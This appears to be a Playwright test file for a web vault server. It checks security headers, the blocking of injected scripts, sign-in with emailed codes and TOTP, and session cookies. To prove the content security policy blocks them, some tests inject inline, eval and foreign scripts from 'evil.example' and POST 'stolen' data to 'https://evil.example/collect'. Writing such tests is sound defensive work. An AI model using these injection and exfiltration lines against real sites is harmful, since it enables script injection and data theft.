import { expect, test } from "@playwright/test";
import { totpAt, totpCounter } from "../../src/server/crypto";
import { mailedCode, openServer, OWNER, reset, SERVER } from "./remote-helpers";

/**
 * The connected mode: the page as a real server hosts it, with the access
 * server and a real SQL database behind it. One server for all these tests,
 * so they run one after the other, each starting from an empty server.
 */
test.describe.configure({ mode: "serial" });

test.beforeEach(async ({ request }) => {
  await reset(request);
});

/** Calls the API from inside the page, as the page's own code does: same site, cookies included. */
const api = (page: import("@playwright/test").Page, method: string, path: string, body?: unknown) =>
  page.evaluate(
    async ([m, p, b]) => {
      const reads = m === "GET";
      const response = await fetch(p as string, { method: m as string, credentials: "same-origin", headers: { "x-ndf-vault": "1", ...(reads ? {} : { "content-type": "application/json" }) }, body: reads ? undefined : JSON.stringify(b ?? {}) });
      return { status: response.status, body: await response.json().catch(() => null) };
    },
    [method, path, body ?? null] as const,
  );

test.describe("what the server tells the browser", () => {
  test("the page runs under a policy that forbids inline scripts, framing and other sites, and it runs without tripping it", async ({ page, request }) => {
    const refused: string[] = [];
    page.on("console", (m) => /Content Security Policy|Refused to/i.test(m.text()) && refused.push(m.text()));
    page.on("pageerror", (e) => refused.push(String(e)));
    const response = await request.get(`${SERVER}/`);
    const policy = response.headers()["content-security-policy"];
    expect(policy).toContain("default-src 'none'");
    expect(policy).toContain("script-src 'self'");
    expect(policy).toContain("connect-src 'self'");
    expect(policy).toContain("frame-ancestors 'none'");
    expect(response.headers()["x-frame-options"]).toBe("DENY");
    expect(response.headers()["x-content-type-options"]).toBe("nosniff");
    expect(response.headers()["referrer-policy"]).toBe("no-referrer");
    // The page holds no script and no style of its own: everything comes from files.
    const html = await response.text();
    expect(html).not.toMatch(/<script(?![^>]*\bsrc=)/);
    expect(html).not.toMatch(/<style/);

    await openServer(page);
    await expect(page.locator("#vault-root")).not.toBeEmpty();
    await page.waitForTimeout(500);
    expect(refused).toEqual([]);
  });

  test("a script that someone managed to inject does not run", async ({ page }) => {
    await openServer(page);
    const ran = await page.evaluate(async () => {
      const w = window as unknown as { __injected?: number };
      const inline = document.createElement("script");
      inline.textContent = "window.__injected = 1";
      document.body.appendChild(inline);
      const foreign = document.createElement("script");
      foreign.src = "https://evil.example/x.js";
      document.body.appendChild(foreign);
      const image = document.createElement("img");
      image.setAttribute("onerror", "window.__injected = 2");
      image.src = "data:image/png;base64,broken";
      document.body.appendChild(image);
      // The browser's inspector, which the test speaks through, is exempt from the policy for the
      // length of its own call. A timer runs later, as the page's own code: that is what gets judged.
      const evaluated = await new Promise<boolean>((resolve) =>
        setTimeout(() => {
          try {
            // eslint-disable-next-line no-eval
            (0, eval)("window.__injected = 3");
            resolve(true);
          } catch {
            resolve(false);
          }
        }, 0),
      );
      const built = await new Promise<boolean>((resolve) =>
        setTimeout(() => {
          try {
            // eslint-disable-next-line no-new-func
            new Function("window.__injected = 4")();
            resolve(true);
          } catch {
            resolve(false);
          }
        }, 0),
      );
      await new Promise((r) => setTimeout(r, 300));
      return { injected: w.__injected ?? null, evaluated, built };
    });
    expect(ran).toEqual({ injected: null, evaluated: false, built: false });
  });

  test("the page cannot send what it holds to another site", async ({ page }) => {
    await openServer(page);
    const reached = await page.evaluate(async () => {
      try {
        await fetch("https://evil.example/collect", { method: "POST", body: "stolen", mode: "no-cors" });
        return true;
      } catch {
        return false;
      }
    });
    expect(reached).toBe(false);
  });
});

test.describe("before anyone signs in", () => {
  test("nothing of the vault exists: no shell, no stored data, no demonstration", async ({ page }) => {
    await openServer(page);
    await expect(page.locator("#vault-root")).not.toBeEmpty();
    await expect(page.locator("#vault-main")).toHaveCount(0);
    await expect(page.locator("[data-access-console]")).toHaveCount(0);
    expect(await page.evaluate(() => typeof (window as unknown as { __ndfDemo?: unknown }).__ndfDemo)).toBe("undefined");
    // The owner's console answers nobody.
    for (const path of ["/api/admin/overview", "/api/admin/applications", "/api/admin/licenses", "/api/admin/settings", "/api/admin/log", "/api/portal/room"]) {
      expect((await api(page, "GET", path)).status, path).toBe(401);
    }
    expect((await api(page, "GET", "/api/me")).body).toEqual({ me: null });
    expect((await api(page, "GET", "/api/public")).body).toMatchObject({ service: "ndf-vault", demo: false });
  });

  test("a deep link into the vault leads nowhere without a session", async ({ page }) => {
    await openServer(page, "access-requests");
    await expect(page.locator("#vault-main")).toHaveCount(0);
    await openServer(page, "folder-legal");
    await expect(page.locator("#vault-main")).toHaveCount(0);
  });
});

test.describe("a session", () => {
  test("lives in a cookie that scripts cannot read, and the owner is not in until the second step is done", async ({ page, request }) => {
    await openServer(page);
    const start = await api(page, "POST", "/api/auth/start", { email: OWNER });
    expect(start.status).toBe(200);
    const verified = await api(page, "POST", "/api/auth/verify", { challengeId: start.body.challengeId, code: await mailedCode(request, OWNER) });
    expect(verified.body.me).toMatchObject({ role: "owner", stage: "totp-enroll" });
    // The browser holds the session; the page's own code cannot see it.
    expect(await page.evaluate(() => document.cookie)).not.toContain("ndfv");
    const cookies = await page.context().cookies(SERVER);
    expect(cookies.find((c) => c.name === "ndfv")).toMatchObject({ httpOnly: true, sameSite: "Lax" });
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(403);

    const setup = await api(page, "POST", "/api/auth/totp/setup");
    const enabled = await api(page, "POST", "/api/auth/totp/enable", { code: await totpAt(setup.body.secret, totpCounter(Date.now())) });
    expect(enabled.body.recoveryCodes).toHaveLength(8);
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(200);

    // Signed in, a reload shows the owner's vault, and the console inside it.
    await page.reload();
    await expect(page.locator("#vault-main")).toBeVisible();
    await page.evaluate(() => void (window.location.hash = "#access"));
    await expect(page.locator("[data-access-console]")).toBeVisible();
    // Connected, the console does not say it is a demonstration.
    await expect(page.locator("[data-demo-notice]")).toHaveCount(0);

    // Signing out ends it at once, here and on the server.
    expect((await api(page, "POST", "/api/auth/signout")).status).toBe(200);
    expect((await api(page, "GET", "/api/admin/overview")).status).toBe(401);
    await page.reload();
    await expect(page.locator("#vault-main")).toHaveCount(0);
  });

  test("a request without the vault header is refused, even from the page itself", async ({ page }) => {
    await openServer(page);
    const bare = await page.evaluate(async () => (await fetch("/api/auth/start", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "a@x.test" }) })).status);
    expect(bare).toBe(403);
  });
});
